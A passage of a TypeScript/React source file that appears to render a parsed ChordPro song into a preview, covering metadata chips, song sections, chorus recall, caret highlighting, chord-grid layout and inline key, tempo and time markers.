        metaLines.lyricists,
        'lyricist',
        'lyricist',
      ),
    );
  }
  if (metadata.arrangers.length > 0) {
    // Arrangers share the composer-side icon — they're the
    // "music arrangement" role, distinct from "lyrics" or
    // "performer", and giving them their own glyph would
    // overcrowd this small attribution row.
    pushAttribution(
      buildMultiValueRow(
        'Arranger',
        metadata.arrangers,
        metaLines.arrangers,
        'arranger',
        'composer',
      ),
    );
  }
  if (attributionSecondary.length > 0) {
    out.push(
      <p key="meta-attribution-secondary" className="meta meta--attribution meta--attribution-secondary">
        {attributionSecondary}
      </p>,
    );
  }

  // Tier 2 — musical params (chips)
  // `sourceLine` accepts either a single line number (single-value
  // metadata like `{capo}`) or an array of lines (multi-value
  // `[Nx]` metadata like `{key}` / `{tempo}` / `{time}`). When the
  // caret sits on any one of the recorded lines the chip lights
  // up, so a song with multiple `{key}` declarations highlights
  // its key chip regardless of which `{key}` line the caret is on.
  function chipSpan(
    keyName: string,
    text: string,
    sourceLine: number | readonly number[] | undefined,
  ): JSX.Element {
    let activeLine: number | undefined;
    let isActive = false;
    if (Array.isArray(sourceLine)) {
      isActive = sourceLine.some((l) => l === active);
      // `data-source-line` is single-valued; pick the first match
      // when active so caret-tracking tools can resolve back to a
      // declaration, otherwise the first declaration as a stable
      // anchor.
      activeLine = sourceLine.find((l) => l === active) ?? sourceLine[0];
    } else if (typeof sourceLine === 'number') {
      isActive = sourceLine === active;
      activeLine = sourceLine;
    }
    return (
      <span
        key={keyName}
        className={isActive ? 'meta__chip line--active' : 'meta__chip'}
        data-source-line={activeLine}
      >
        {text}
      </span>
    );
  }
  // `{key}` / `{tempo}` / `{time}` are now surfaced inline at
  // each directive's source position via the `.meta-inline`
  // markers (key signature glyph, animated metronome, time
  // signature with conductor dot), so duplicating them in the
  // header chip strip is pure redundancy. The chip row keeps
  // ONLY the values that have no positional marker — `{capo}`
  // (modelled as a song-global, with a "Multiple capo settings"
  // warning when declared more than once) and `{duration}`
  // (purely informational, no inline representation).
  const paramChips: JSX.Element[] = [];
  if (metadata.capo) paramChips.push(chipSpan('capo', `Capo ${metadata.capo}`, metaLines.capo));
  if (metadata.duration)
    paramChips.push(chipSpan('duration', metadata.duration, metaLines.duration));
  if (paramChips.length > 0) {
    out.push(
      <p key="meta-params" className="meta meta--params">
        {paramChips}
      </p>,
    );
  }

  // Tier 3 — supplementary (album / year / copyright)
  const supplementary: JSX.Element[] = [];
  const pushSupp = (node: JSX.Element): void => {
    if (supplementary.length > 0) {
      supplementary.push(
        <Fragment key={`ssep-${supplementary.length}`}> · </Fragment>,
      );
    }
    supplementary.push(node);
  };
  if (metadata.album) {
    // `{album}` gets a record/CD icon + "Album:" label so the
    // supplementary row reads as a labelled attribute rather
    // than a bare title. Year and copyright stay unlabelled —
    // their visual form (a 4-digit year, a `©` glyph) carries
    // the role on its own.
    pushSupp(
      <Fragment key="album">
        <RoleIcon kind="album" className="meta__role-icon" />
        <span className="meta__label" aria-hidden="true">
          Album:{' '}
        </span>
        {metaSpan('album', metadata.album, metaLines.album, active)}
      </Fragment>,
    );
  }
  if (metadata.year) pushSupp(metaSpan('year', metadata.year, metaLines.year, active));
  if (metadata.copyright)
    pushSupp(metaSpan('copyright', metadata.copyright, metaLines.copyright, active));
  if (supplementary.length > 0) {
    out.push(
      <p key="meta-supplementary" className="meta meta--supplementary">
        {supplementary}
      </p>,
    );
  }
  // Tags get their own row — `{tag}` is a categorization
  // signal (genre / mood / capo-style) rather than a song
  // attribute, so visually separating it from the main meta
  // strip keeps the eye-flow clean.
  if (metadata.tags.length > 0) {
    out.push(
      <p key="tags" className="meta meta--tags">
        {metadata.tags.map((tag, i) => {
          const sourceLine = metaLines.tags[i];
          const isActive = sourceLine !== undefined && sourceLine === active;
          return (
            <span
              key={i}
              className={isActive ? 'tag line--active' : 'tag'}
              data-source-line={sourceLine}
            >
              <RoleIcon kind="tag" className="tag__icon" />
              {tag}
            </span>
          );
        })}
      </p>,
    );
  }
  return out;
}

// ---- Top-level walker ----------------------------------------------

interface WalkContext {
  /** When non-null, lines are pushed into this section's children. */
  section: SectionState | null;
  /**
   * Running font/size/colour state — updated by `{Xfont}` /
   * `{Xsize}` / `{Xcolour}` directives, picked up by every line
   * emitted afterwards. Mirrors `chordsketch-render-html`'s
   * `FormattingState` so the same state-machine semantics apply
   * (in-chorus directives are scoped via the save/restore
   * pattern below).
   */
  fmt: FormattingState;
  /**
   * Saved formatting state captured on `{start_of_chorus}` so
   * in-chorus directives don't leak out — restored on
   * `{end_of_chorus}`. Matches the Rust renderer's behaviour.
   */
  savedFmt: FormattingState | null;
  bodySections: Set<BodySectionName>;
  /**
   * Output buffer for top-level (non-section) elements. The walker
   * appends a finished section's `<section>` into this buffer when
   * the section closes.
   */
  out: JSX.Element[];
  /**
   * Buffered body of the most recently closed chorus section,
   * captured so `{chorus}` recall directives can replay the
   * chorus inline. Mirrors `chordsketch-render-html`'s
   * "remember-last-chorus" state machine. `null` until the
   * first `{start_of_chorus}` / `{end_of_chorus}` pair has been
   * walked.
   */
  lastChorusBody: JSX.Element[] | null;
  /**
   * Display label of the last chorus, so a `{chorus}` recall
   * with no override label can reuse it instead of defaulting to
   * the generic "Chorus".
   */
  lastChorusLabel: string | null;
  /**
   * 1-indexed source line whose corresponding rendered element
   * should pick up the `line--active` modifier (see
   * `RenderChordproAstOptions.activeSourceLine`). `undefined`
   * disables the marker.
   */
  activeSourceLine?: number;
  /**
   * Approximate caret column ratio (0..1) the walker uses to drop
   * a `<span class="caret-marker">` inside the active element.
   * `undefined` skips the marker. Pre-computed from
   * `caretColumn / max(caretLineLength, 1)` so the walker doesn't
   * need to clamp on the hot path. Used as the default for line
   * kinds that don't supply a more accurate per-line ratio (see
   * `lyricsCaretRatio` for the lyrics-line override that
   * compensates for `[chord]` brackets not occupying rendered
   * space).
   */
  caretRatio?: number;
  /**
   * Raw caret column reported by the editor (0-indexed,
   * SOURCE characters). Kept alongside `caretRatio` so
   * per-line overrides (currently lyrics lines) can recompute a
   * line-specific ratio instead of using the linear source-
   * column fallback.
   */
  caretColumn?: number;
  /** Raw line length (SOURCE characters) for the same purpose. */
  caretLineLength?: number;
  /**
   * The song's PRIMARY `{key}` value (last-wins `metadata.key`),
   * cached here so the body's `{key}` inline marker can detect
   * whether a given `{key}` directive is the song-primary one
   * and therefore the target of the host's `transposedKey`
   * option. Pre-computed to avoid passing `song.metadata`
   * through the body-line walker. `null` when no key is set.
   */
  primaryKey: string | null;
  /**
   * Sounding key (concert pitch) after the host's
   * `RenderChordproAstOptions.transposedKey` was applied to the
   * primary written key. When set AND different from
   * `primaryKey`, the body's `{key}` inline marker emits a
   * paired "Written / Sounding" display matching the Perl
   * `key_print` / `key_sound` distinction. `null` when no
   * transposition is active or it lands on the same key.
   *
   * Retained as a back-compat path for hosts that supply only
   * the primary `transposedKey` and not the full
   * `transposedKeyDirectives` map; the body walker prefers the
   * map when it has an entry for the directive's value (#2525).
   */
  soundingKey: string | null;
  /**
   * Per-directive transposed-key map keyed by the **canonical**
   * `{key:}` directive value (spelled-out form, e.g.
   * `{ "G major": "A major", "D major": "E major" }` for a song
   * with both directives transposed +2). Sister-site to the
   * Rust renderers' inline `canonical_transposed_key_with_style`
   * calls per `{key:}` directive — without this channel the
   * walker only knew the song-primary's transposition and fell
   * back to the authored value for every other directive,
   * diverging from the static-output renderers. The host
   * supplies this map via
   * `RenderChordproAstOptions.transposedKeyDirectives`; closes
   * #2525.
   */
  transposedKeyDirectives: Record<string, string>;
  /**
   * Chord drag-and-drop callback (see
   * `RenderChordproAstOptions.onChordReposition`). When
   * `undefined`, the walker emits inert `.chord` / `.lyrics`
   * elements; when set, `.chord` becomes draggable and
   * `.lyrics` becomes a drop target.
   */
  onChordReposition?: (event: ChordRepositionEvent) => void;
  /**
   * Click-to-focus + nudge selection state + setter (#2614),
   * forwarded from `RenderChordproAstOptions`. Both must be present
   * for the nudge interaction; `setChordSelection` undefined leaves
   * drag-and-drop working but disables click-to-nudge.
   */
  chordSelection?: ChordSelection | null;
  setChordSelection?: (next: ChordSelection | null) => void;
  /** Chord-audio config (#2650), forwarded from
   * `RenderChordproAstOptions`. `null` keeps chords inert. */
  chordAudio?: ChordAudioConfig | null;
  /**
   * Diagram state (visibility / mode / instrument / position) resolved
   * once over the whole song. The per-line chord-block renderer reads
   * this to decide inline / hover rendering above the lyrics,
   * and the end-of-song grid reuses it. `null` when `chordDiagrams` is
   * not enabled.
   */
  diagramsState?: DiagramsState | null;
  /**
   * Per-`{define}` chord voicings collected once so inline / hover
   * diagrams honour user-defined shapes (mirrors the end-of-song grid).
   */
  diagramDefines?: ReadonlyArray<readonly [string, string]>;
  /**
   * Consumer-supplied default instrument / orientation for diagrams,
   * copied from `options.chordDiagrams` so the per-line chord-block
   * renderer (which only has `ctx`, not `options`) can fall back to
   * them for inline / hover diagrams.
   */
  chordDiagramsInstrument?: ChordDiagramInstrument;
  chordDiagramsOrientation?: ChordDiagramOrientation;
}

/**
 * Wrap `s` as a CSS string literal so it is safe to embed in a
 * CSS `content:` property via a custom property. Escapes
 * backslash and the closing double-quote, and collapses the
 * three newline variants (U+000A LF, U+000D CR, U+000C FF)
 * to a literal space — an unescaped newline terminates a CSS
 * string and would produce a parse error causing the
 * `::before` sizer pseudo to silently fall back to `''`.
 * The collapse-to-space form is preferred over CSS hex
 * (`\\A` / `\\D` / `\\C`) for the sizer use case: the
 * pseudo's content is invisible and only used for
 * `min-content` width measurement, where a single horizontal
 * run is the intended geometry.
 */
function cssStringLiteral(s: string): string {
  return `"${s
    .replace(/\\/g, '\\\\')
    .replace(/"/g, '\\"')
    .replace(/[\n\r\f]/g, ' ')}"`;
}

function flushSection(ctx: WalkContext, key: number): void {
  if (!ctx.section) return;
  const { name, label, children, startLine, labelStyle, sectionStyle } = ctx.section;
  const labelText = label ?? SECTION_LABEL_DEFAULT[name];
  // Each section gets a stable `id` derived from its start line so
  // the `<section>` can `aria-labelledby` the heading. Without the
  // heading being inside the section, screen readers wouldn't pick
  // up the section name; with `aria-labelledby` they announce it.
  const labelId = labelText ? `cs-section-${startLine}` : undefined;
  const labelNode = labelText ? (
    <h3
      key="label"
      id={labelId}
      className="section-label"
      style={labelStyle ?? undefined}
    >
      {labelText}
    </h3>
  ) : null;
  // Whole-section highlight: when the caret sits on the
  // `start_of_*` directive that opened this section OR on the
  // `end_of_*` directive that closes it (key = endLine here,
  // since flushSection is invoked from `handleDirective` on the
  // end directive), tag the wrapper `<section>` with both
  // `line--active` and the start-line's `data-source-line`. The
  // child lines retain their own per-line `data-source-line`
  // attributes — clicking inside the section body still
  // highlights only that lyric row, as before.
  const endLine = key;
  const sectionActive =
    ctx.activeSourceLine !== undefined &&
    (ctx.activeSourceLine === startLine || ctx.activeSourceLine === endLine);
  const sectionClassName = sectionActive ? `${name} line--active` : name;
  // For grid sections, propagate section-wide layout metadata
  // (longest label/comment text, widest barline kind) via CSS
  // custom properties on the `<section>` so every row's
  // `::before` sizer and body grid resolve to the same X
  // positions. The per-row metadata is published as data-*
  // attributes by `renderGridLine`; this loop reads it back
  // and folds it into the section style.
  let sectionStyleObj: CSSProperties | undefined = sectionStyle ?? undefined;
  if (name === 'grid') {
    let longestLabel = '';
    let longestComment = '';
    let maxBarlineEm = 0.3;
    for (const child of children) {
      if (!isValidElement(child)) continue;
      const props = child.props as {
        'data-label-text'?: string;
        'data-comment-text'?: string;
        'data-max-barline-em'?: number;
      };
      const lt = props['data-label-text'];
      if (typeof lt === 'string' && lt.length > longestLabel.length) {
        longestLabel = lt;
      }
      const ct = props['data-comment-text'];
      if (typeof ct === 'string' && ct.length > longestComment.length) {
        longestComment = ct;
      }
      const w = props['data-max-barline-em'];
      if (typeof w === 'number' && w > maxBarlineEm) {
        maxBarlineEm = w;
      }
    }
    sectionStyleObj = {
      ...(sectionStyleObj ?? {}),
      ['--cs-grid-label-max-text' as never]: cssStringLiteral(longestLabel),
      ['--cs-grid-comment-max-text' as never]: cssStringLiteral(longestComment),
      // Barline-slot width for the body grid in each row. Set
      // from the widest barline kind appearing anywhere in this
      // section so every barline slot in every row is identical
      // — that's what gives same-bar-count rows pixel-aligned
      // bar widths even when their intermediate barline kinds
      // differ (a row of `|` separators and a row containing
      // `:|:` end up with the same per-bar X span).
      ['--cs-grid-barline-slot' as never]: `${maxBarlineEm}em`,
    };
  }
  ctx.out.push(
    <section
      key={key}
      className={sectionClassName}
      style={sectionStyleObj}
      data-source-line={startLine}
      aria-labelledby={labelId}
    >
      {labelNode}
      {children}
    </section>,
  );
  // Capture the chorus body for `{chorus}` recall replay. Other
  // section families (verse / bridge / tab / grid / delegate)
  // don't have a recall directive in ChordPro, so only the
  // chorus family is buffered.
  if (name === 'chorus') {
    ctx.lastChorusBody = children;
    ctx.lastChorusLabel = labelText ?? null;
  }
  ctx.section = null;
}

function pushElement(
  ctx: WalkContext,
  element: JSX.Element,
  sourceLine?: number,
  /**
   * Per-line override for the caret marker's `left:` ratio:
   * - `undefined` — no override; inherit the linear
   *   source-column fallback stored on `ctx.caretRatio`.
   * - `0..1` — explicit horizontal ratio on the line element.
   * - `null` — explicitly suppress the line-level marker. Used
   *   when the marker has already been embedded inside a
   *   sub-element (e.g. a chord-bearing lyrics line where the
   *   marker is placed inside the matching `.chord` or
   *   `.lyrics` row by `renderLyricsLine`). Without this
   *   sentinel, `pushElement` would fall through to
   *   `ctx.caretRatio` and inject a duplicate line-level
   *   marker on top of the per-row one.
   */
  caretRatioOverride?: number | null,
): void {
  // When a 1-indexed source-line marker is provided, decorate the
  // root element of the line with:
  //   - a `data-source-line="<n>"` attribute so consumers can map
  //     DOM nodes back to source positions (used by the
  //     editor↔preview caret sync in the playground).
  //   - a `line--active` class on the element's existing `className`
  //     when the line matches `ctx.activeSourceLine`. The class is
  //     additive — pre-existing classes (`line`, `comment`,
  //     `comment-box`, etc.) survive.
  //   - a `<span class="caret-marker">` child positioned via
  //     `left: <caretRatio * 100>%` when the line is active AND a
  //     caret ratio is set. Lets the preview show "where in the
  //     line" the editor caret is, not just which line.
  let decorated = element;
  if (sourceLine !== undefined && isValidElement(element)) {
    const props = element.props as {
      className?: string;
      children?: ReactNode;
      [key: string]: unknown;
    };
    const isActive =
      ctx.activeSourceLine !== undefined && ctx.activeSourceLine === sourceLine;
    const nextClass = isActive
      ? `${props.className ? `${props.className} ` : ''}line--active`
      : props.className;
    // Resolve the marker's horizontal ratio:
    // - explicit `null` from the caller suppresses the marker
    //   (sub-element already owns it — chord-bearing lyrics
    //   line);
    // - explicit number overrides the walker default;
    // - `undefined` falls through to `ctx.caretRatio`.
    const effectiveRatio =
      caretRatioOverride === null
        ? undefined
        : caretRatioOverride ?? ctx.caretRatio;
    const markerSuppressed = caretRatioOverride === null;
    // Skip the in-element caret marker for narrow inline chips
    // (`{key}` / `{tempo}` / `{time}` `.meta-inline` markers).
    // Their visual width has no relationship to the source line's
    // character count, so a `left: ratio%` positioned inside the
    // chip lands somewhere meaningless — typically pinned to the
    // chip's right edge for any caret column past the chip's
    // narrow span. The `line--active` background highlight on the
    // chip itself is enough to signal which line the editor caret
    // is on; the in-element marker is reserved for full-width
    // elements (lyrics rows, comments, grid bars) where chip-
    // relative positioning IS meaningful.
    const classStr = typeof props.className === 'string' ? props.className : '';
    const isInlineChip = /\bmeta-inline\b/.test(classStr);
    const shouldInjectMarker =
      isActive && effectiveRatio !== undefined && !isInlineChip && !markerSuppressed;
    decorated = cloneElement(
      element,
      {
        'data-source-line': sourceLine,
        ...(nextClass !== undefined ? { className: nextClass } : {}),
      } as Partial<typeof props>,
      ...(shouldInjectMarker
        ? [
            <span
              key="__caret-marker"
              className="caret-marker"
              aria-hidden="true"
              style={{ left: `${(effectiveRatio ?? 0) * 100}%` }}
            />,
            props.children as ReactNode,
          ]
        : []),
    );
  }
  if (ctx.section) {
    ctx.section.children.push(decorated);
  } else {
    ctx.out.push(decorated);
  }
}

const FORMATTING_TAGS: ReadonlySet<ChordproDirectiveKind['tag']> = new Set<
  ChordproDirectiveKind['tag']
>([
  'textFont', 'textSize', 'textColour',
  'chordFont', 'chordSize', 'chordColour',
  'tabFont', 'tabSize', 'tabColour',
  'titleFont', 'titleSize', 'titleColour',
  'chorusFont', 'chorusSize', 'chorusColour',
  'labelFont', 'labelSize', 'labelColour',
  'gridFont', 'gridSize', 'gridColour',
]);

function handleDirective(
  ctx: WalkContext,
  directive: ChordproDirective,
  key: number,
): void {
  // Switch on `directive.kind` directly so TypeScript narrows to
  // the discriminated-union member at every branch. Destructuring
  // `tag` into a plain `string` would lose the narrowing and
  // force casts at every payload-bearing branch.
  const kind = directive.kind;

  const bodyEdge = /^(start|end)Of(Chorus|Tab|Grid)$/.exec(kind.tag);
  if (bodyEdge) {
    const name = bodyEdge[2]!.toLowerCase() as BodySectionName;
    if (bodyEdge[1] === 'start') ctx.bodySections.add(name);
    else ctx.bodySections.delete(name);
  }

  // Font / size / colour directive — mutate the walker's running
  // `FormattingState` so subsequent lines / sections pick up the
  // new style. No DOM emit on its own; the next emitted element
  // reads from `ctx.fmt`. Mirrors
  // `chordsketch-render-html::FormattingState::apply`.
  if (FORMATTING_TAGS.has(kind.tag)) {
    applyFormattingDirective(ctx.fmt, kind.tag, directive.value);
    return;
  }

  // Section open — named (chorus / verse / bridge / tab / grid /
  // delegate) and custom (`{start_of_<name>}`).
  if (kind.tag in SECTION_TAG_TO_NAME) {
    // If a previous section was still open, flush it before
    // opening a new one — `<section>` nesting is not part of the
    // ChordPro grammar, so the lenient path is "implicit close".
    flushSection(ctx, key * 1000);
    // On `{start_of_chorus}`, save the current formatting state so
    // any in-chorus `{Xfont}` / `{Xsize}` / `{Xcolour}` directives
    // don't leak out when the chorus closes. Matches the Rust
    // renderer's save / restore semantics. Other section families
    // do not establish a formatting scope — their directives
    // affect the rest of the song.
    if (kind.tag === 'startOfChorus') {
      ctx.savedFmt = cloneFormattingState(ctx.fmt);
    }
    // For grid sections the directive's `value` may carry an
    // attribute payload (`shape="..." label="..."`) or a
    // legacy colon-form label. Resolve the human-readable
    // label by preferring `label="..."` when present, falling
    // back to the value when it doesn't contain `=`, otherwise
    // null so the section heading defaults to "Grid". Sister-
    // site to the Rust renderers' `extract_grid_label` flow.
    const isGrid = kind.tag === 'startOfGrid';
    const gridLabel = isGrid
      ? (() => {
          const v = directive.value ?? '';
          const extracted = extractGridLabel(v);
          if (extracted !== null) return extracted;
          if (!v.includes('=')) return v.length > 0 ? v : null;
          return null;
        })()
      : sectionLabelValue(directive.value ?? null);
    ctx.section = {
      name: SECTION_TAG_TO_NAME[kind.tag]!,
      label: gridLabel,
      children: [],
      startLine: key,
      gridShape: isGrid ? parseGridShape(directive.value ?? '') : null,
      labelStyle: elementStyleToCss(ctx.fmt.label),
      sectionStyle:
        kind.tag === 'startOfChorus' ? elementStyleToCss(ctx.fmt.chorus) : null,
    };
    return;
  }
  if (kind.tag === 'startOfSection') {
    flushSection(ctx, key * 1000);
    ctx.section = {
      // Custom section name lands as `section-<sanitized_name>`
      // — matches `chordsketch-render-html`'s
      // `<section class="section-<sanitized_name>">` contract for
      // `{start_of_<name>}` directives. Sanitisation is the same
      // JS port as `sanitize_css_class` above.
      name: `section-${sanitizeCssClass(kind.value)}`,
      label: sectionLabelValue(directive.value ?? null),
      children: [],
      startLine: key,
      gridShape: null,
      labelStyle: elementStyleToCss(ctx.fmt.label),
      sectionStyle: null,
    };
    return;
  }

  // Section close — named + custom.
  if (kind.tag in END_TAG_TO_NAME || kind.tag === 'endOfSection') {
    // Restore the pre-chorus formatting state captured on
    // `{start_of_chorus}` so in-chorus styles don't leak out. A
    // mismatched `{end_of_chorus}` (no matching `{start_of_chorus}`)
    // falls through with `savedFmt === null`, leaving the running
    // state untouched — same as the Rust renderer.
    if (kind.tag === 'endOfChorus' && ctx.savedFmt !== null) {
      ctx.fmt = ctx.savedFmt;
      ctx.savedFmt = null;
    }
    flushSection(ctx, key);
    return;
  }

  // `{chorus}` recall — replay the most-recently-closed chorus's
  // body inline. Matches `chordsketch-render-html`'s recall
  // behaviour: a `{chorus}` directive with no body emits a
  // `<div class="chorus-recall">` containing a label + a fresh
  // copy of the buffered chorus children. Until a chorus has
  // been declared the recall has nothing to replay; emit just
  // the label so the CSS hook still lands.
  if (kind.tag === 'chorus') {
    const labelText =
      sectionLabelValue(directive.value ?? null) ?? ctx.lastChorusLabel ?? 'Chorus';
    const replay = ctx.lastChorusBody;
    pushElement(
      ctx,
      <div key={key} className="chorus-recall">
        <h3
          className="section-label"
          style={elementStyleToCss(ctx.fmt.label) ?? undefined}
        >
          {labelText}
        </h3>
        {replay
          ? // Children are re-keyed under a `recall-` namespace so
            // a single song with multiple `{chorus}` recalls does
            // not produce duplicate keys on the same level.
            replay.map((child, i) => (
              <Fragment key={`recall-${i}`}>{child}</Fragment>
            ))
          : null}
      </div>,
    );
    return;
  }

  // Image directive — narrowing on `kind.tag === 'image'` lets
  // TypeScript see `kind.value` as `ChordproImageAttributes`.
  if (kind.tag === 'image') {
    const img = renderImage(kind.value, key);
    if (img) pushElement(ctx, img);
    return;
  }

  // `{key}` / `{tempo}` / `{time}` are spec'd as `[Nx] [Pos]` —
  // every declaration applies forward from its position in the
  // song. Phase B of #2454 renders a small inline marker at the
  // directive's source position so a reader can see *where*
  // mid-song key / tempo / meter changes happen. The header chip
  // (Phase A) shows the joined list of every value; this marker
  // is what makes the *position* aspect visible. Sister-site to
  // `crates/render-html/src/lib.rs::render_song_body_into` (Rust
  // emits the matching `<p class="meta-inline …">` shape).
  // Each kind ships a music-notation icon next to the text label
  // (Phase B follow-up of #2454): treble-clef + key signature for
  // `{key}`, an animated mini metronome for `{tempo}`, and a
  // stacked numerator / denominator glyph for `{time}`. The
  // glyphs live in `music-glyphs.tsx`; styles for the metronome
  // animation and the stacked time-signature typography live in
  // `styles.css` (gated on `prefers-reduced-motion: reduce` for
  // the metronome).
  if (kind.tag === 'key' && directive.value && directive.value.trim().length > 0) {
    const keyName = directive.value.trim();
    // Resolve the sounding (transposed) value for this specific
    // directive. Prefer the per-directive map (#2525) — it
    // covers every `{key:}` directive in the song, primary and
    // mid-song alike, computed via the same
    // `canonical_transposed_key_with_style` +
    // `transposed_key_prefers_flat` pair the Rust renderers use,
    // so the four surfaces agree on the displayed transposed
    // value. Fall back to the older `soundingKey` channel (which
    // only knows the song-primary's transposition) for hosts
    // that haven't been updated yet — that path's behaviour is
    // unchanged: it pairs the primary `{key:}` only and leaves
    // mid-song directives authored.
    const mappedSounding = ctx.transposedKeyDirectives[keyName];
    const soundingFromMap =
      mappedSounding !== undefined && mappedSounding !== keyName ? mappedSounding : null;
    const soundingFromPrimary =
      ctx.soundingKey != null && ctx.primaryKey != null && keyName === ctx.primaryKey
        ? ctx.soundingKey
        : null;
    const sounding = soundingFromMap ?? soundingFromPrimary;
    // The whole chip is an interactive key-audition control: clicking
    // anywhere on it plays the key's scale + tonic triad (major or minor)
    // via the `useKeyAudio` Web Audio hook. `<KeySignatureButton>` renders
    // the chip root itself — a `<button>` when Web Audio is available, a
    // plain `<span>` (byte-identical to the pre-#2658 markup) otherwise —
    // so `pushElement` decorates it with `data-source-line` / `line--active`
    // via the forwarded props. When a transpose is active it shows the
    // Original → Playing pair and auditions the sounding key.
    pushElement(
      ctx,
      <KeySignatureButton
        key={key}
        keyName={keyName}
        soundingKey={sounding}
        className={
          sounding !== null
            ? 'meta-inline meta-inline--key meta-inline--key-pair'
            : 'meta-inline meta-inline--key'
        }
      />,
      key, // source-line for `line--active` decoration
    );
    return;
  }
  if (kind.tag === 'tempo' && directive.value && directive.value.trim().length > 0) {
    const bpmRaw = directive.value.trim();
    const bpm = Number.parseInt(bpmRaw, 10);
    const safeBpm = Number.isFinite(bpm) && bpm > 0 ? bpm : 60;
    pushElement(
      ctx,
      // The whole chip is the interactive metronome control: clicking
      // anywhere on it plays an audible metronome at the BPM, and the
      // frame pulses while playing. `<MetronomeButton>` renders the
      // chip root itself (a `<button>` when Web Audio is available, a
      // plain `<span>` otherwise) so `pushElement` decorates it with
      // `data-source-line` / `line--active` via the forwarded props.
      // The metronome glyph carries the marker's meaning on its own —
      // no "Tempo:" label — and the conventional Italian marking
      // (Allegro, Andante, …) is appended in parens when the BPM
      // matches one.
      <MetronomeButton
        key={key}
        bpm={safeBpm}
        bpmRaw={bpmRaw}
        className="meta-inline meta-inline--tempo"
      />,
      key, // source-line for `line--active` decoration
    );
    return;
  }
  if (kind.tag === 'time' && directive.value && directive.value.trim().length > 0) {
    const timeValue = directive.value.trim();
    pushElement(
      ctx,
      <span key={key} className="meta-inline meta-inline--time">
        <span className="meta-inline__label">Time:</span>{' '}
        <TimeSignatureGlyph value={timeValue} className="meta-inline__glyph" />
      </span>,
      key, // source-line for `line--active` decoration
    );
    return;
  }

  // Page-control / song-boundary directives — no DOM impact on the
  // React preview (pagination is renderer-specific to PDF; song
  // boundaries are split-at-parse-time).
  // Diagrams toggle / config override / generic meta / chord
  // definitions — consumed by the renderer's setup phase, no body
  // output. Metadata-class directives (title, artist, etc.) are
  // surfaced via the `metadata` block, not as inline lines, so
  // ignore them here too.
  // Unknown directives — fail-soft drop, matching
  // `chordsketch-render-html`'s behaviour for unknown directive
  // names (the parser still preserves them in `Metadata.custom`).
}

function renderLine(ctx: WalkContext, line: ChordproLine, key: number): void {
  // `key` doubles as the 1-indexed source-line number — the AST's
  // `lines: ChordproLine[]` array is in source order, so the
  // walker's natural `index + 1` is the line number consumers can
  // use to map preview elements back to editor positions.
  const sourceLine = key;
  switch (line.kind) {
    case 'lyrics': {
      // Inside `{start_of_grid}` we replace the plain lyrics row
      // with an iReal Pro-style structured grid: bars separated
      // by vertical barlines, repeat / volta / final markers
      // rendered as glyphs, chord names typeset, beat dots
      // (`.`) shown as muted continuation marks.
      if (ctx.section?.name === 'grid') {
        const gridLine = renderGridLine(
          line.value,
          key,
          bodyStyle(ctx.fmt, ctx.bodySections),
          elementStyleToCss({ ...emptyElementStyle(), colour: ctx.fmt.grid.colour }),
        );
        const gridRatio =
          ctx.activeSourceLine === sourceLine &&
          ctx.caretColumn !== undefined &&
          ctx.caretLineLength !== undefined
            ? Math.min(1, Math.max(0, ctx.caretColumn / Math.max(1, ctx.caretLineLength)))
            : undefined;
        pushElement(ctx, gridLine, sourceLine, gridRatio);
        return;
      }
      // Compute the per-line caret placement. A chord-bearing
      // line renders as two stacked rows per segment (`.chord`
      // above `.lyrics`); the editor caret belongs to exactly
      // one of those rows depending on whether it sits inside a
      // `[chord]` bracket or in the lyric text. `caretPlacement`
      // disambiguates and returns either a per-row placement
      // (`row: 'chord'|'lyrics'`) — embedded inside the matching
      // `.chord-block` sub-element by `renderLyricsLine` — or
      // `row: 'line'` for chord-less lines, where the line-level
      // marker is injected by `pushElement` via the
      // `caretRatioOverride` parameter.
      const placement =
        ctx.activeSourceLine === sourceLine &&
        ctx.caretColumn !== undefined &&
        ctx.caretLineLength !== undefined
          ? caretPlacement(line.value, ctx.caretColumn, ctx.caretLineLength)
          : null;
      // `LyricsLine` now renders every caret-marker variant
      // internally (chord row / lyrics row / line row), so
      // `pushElement` must NOT inject a line-level marker on
      // top of the one inside the component. `null` is the
      // sentinel that says "marker is already placed, leave the
      // element alone". `pushElement` still applies the
      // `line--active` className and `data-source-line` attr
      // via `cloneElement` — the component forwards those onto
      // its root `.line` div.
      const repositionCtx = ctx.onChordReposition
        ? {
            sourceLine,
            onChordReposition: ctx.onChordReposition,
            nudge: ctx.setChordSelection
              ? {
                  selected: ctx.chordSelection ?? null,
                  setSelected: ctx.setChordSelection,
                }
              : null,
          }
        : null;
      pushElement(
        ctx,
        renderLyricsLine(
          line.value,
          key,
          ctx.fmt,
          bodyStyle(ctx.fmt, ctx.bodySections),
          placement,
          repositionCtx,
          ctx.diagramsState && ctx.diagramsState.visible
            ? {
                mode: ctx.diagramsState.mode,
                instrument:
                  ctx.diagramsState.instrument ??
                  ctx.chordDiagramsInstrument ??
                  'guitar',
                orientation: ctx.chordDiagramsOrientation,
                defines: ctx.diagramDefines,
              }
            : null,
          ctx.chordAudio,
        ),
        sourceLine,
        null,
      );
      return;
    }
    case 'comment':
      pushElement(ctx, renderComment(
        line.style,
        line.text,
        key,
        bodyStyle(ctx.fmt, ctx.bodySections),
      ), sourceLine);
      return;
    case 'empty':
      // Empty lines are visual spacing; hide them from assistive
      // tech so screen readers don't announce a blank pause.
      pushElement(
        ctx,
        <div key={key} className="empty-line" aria-hidden="true" />,
        sourceLine,
      );
      return;
    case 'directive':
      handleDirective(ctx, line.value, key);
      return;
  }
}

/**
 * Top-level renderer: AST → React tree. The output is wrapped in
 * `<div class="song">` to match `chordsketch-render-html`'s
 * top-level container so existing CSS (and any consumer
 * stylesheet keyed on `.song`) lights up unchanged.
 *
 * @param song    Parsed AST returned by
 *                `@chordsketch/wasm::parseChordpro*`.
 * @param options Optional render hints — currently just the
 *                transposed key string so the metadata strip can
 *                show "Original Key X · Play Key Y". Pass `{}`
 *                (or omit) to keep the legacy single-key form.
 */
export function renderChordproAst(
  song: ChordproSong,
  options: RenderChordproAstOptions = {},
): JSX.Element {
  // While a chord is selected, suppress the preview caret-marker: the
  // selected-chord badge already marks the position, and the marker's
  // blink animation otherwise fights the badge's styling (#2648). The
  // selection only exists when the caret is on a chord, so dropping the
  // marker then loses nothing — it returns the moment the caret moves
  // back into the lyrics and the selection clears.
  const caretSuppressed = options.chordSelection != null;
  const effectiveCaretColumn = caretSuppressed ? undefined : options.caretColumn;
  const effectiveCaretLineLength = caretSuppressed ? undefined : options.caretLineLength;
  const ctx: WalkContext = {
    section: null,
    out: [],
    lastChorusBody: null,
    lastChorusLabel: null,
